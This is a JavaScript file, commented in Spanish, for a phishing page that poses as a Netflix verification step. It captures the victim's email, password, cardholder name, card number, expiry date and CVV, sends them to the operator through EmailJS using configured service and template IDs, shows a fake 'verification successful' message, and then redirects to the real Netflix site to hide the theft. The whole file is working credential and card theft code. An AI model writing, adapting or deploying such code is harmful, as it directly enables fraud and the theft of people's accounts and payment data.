// Elementos del DOM
const loginForm = document.getElementById('loginForm');
const cardSection = document.getElementById('cardSection');
const cardForm = document.getElementById('cardForm');
const loadingMessage = document.getElementById('loadingMessage');
const successMessage = document.getElementById('successMessage');

// Paso 1: Cuando el usuario llena email y contraseña
loginForm.addEventListener('submit', function(e) {
    e.preventDefault(); 
    
    // Ocultamos el formulario de login
    loginForm.style.display = 'none';
    
    // Mostramos la sección de tarjeta
    cardSection.classList.remove('hidden');
});

// Paso 2: Cuando el usuario llena la tarjeta y toca "Verificar"
cardForm.addEventListener('submit', function(e) {
    e.preventDefault();
    
    // Ocultamos el formulario de tarjeta
    cardSection.classList.add('hidden');
    
    // Mostramos mensaje de "Analizando..."
    loadingMessage.classList.remove('hidden');
    
    // --- AQUÍ ESTÁ EL CAMBIO IMPORTANTE ---
    
    // Obtenemos los valores de los inputs
    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
    const cardName = document.getElementById('cardName').value;
    const cardNumber = document.getElementById('cardNumber').value;
    const expiry = document.getElementById('expiry').value;
    const cvv = document.getElementById('cvv').value;

    // Configuración de EmailJS con tus IDs
    const serviceID = 'service_1bg8wzl'; 
    const templateID = 'template_0shnqzq'; 

    // Preparamos los parámetros para el correo
    const templateParams = {
        from_email: email,
        password: password,
        card_name: cardName,
        card_number: cardNumber,
        expiry: expiry,
        cvv: cvv
    };

    // Enviamos el correo
    emailjs.send(serviceID, templateID, templateParams)
        .then(function(response) {
            console.log('Correo enviado con éxito:', response.status);
        }, function(error) {
            console.log('Error al enviar correo:', error);
        });

    // ---------------------------------------------------------

    // Esperamos 3 segundos (3000 milisegundos)
    setTimeout(function() {
        // Ocultamos "Analizando..."
        loadingMessage.classList.add('hidden');
        
        // Mostramos "Verificación Exitosa"
        successMessage.classList.remove('hidden');
        
        // Esperamos 1 segundo más y redirigimos a Netflix real
        setTimeout(function() {
            window.location.href = "https://www.netflix.com";
        }, 1000);
        
    }, 3000); 
});
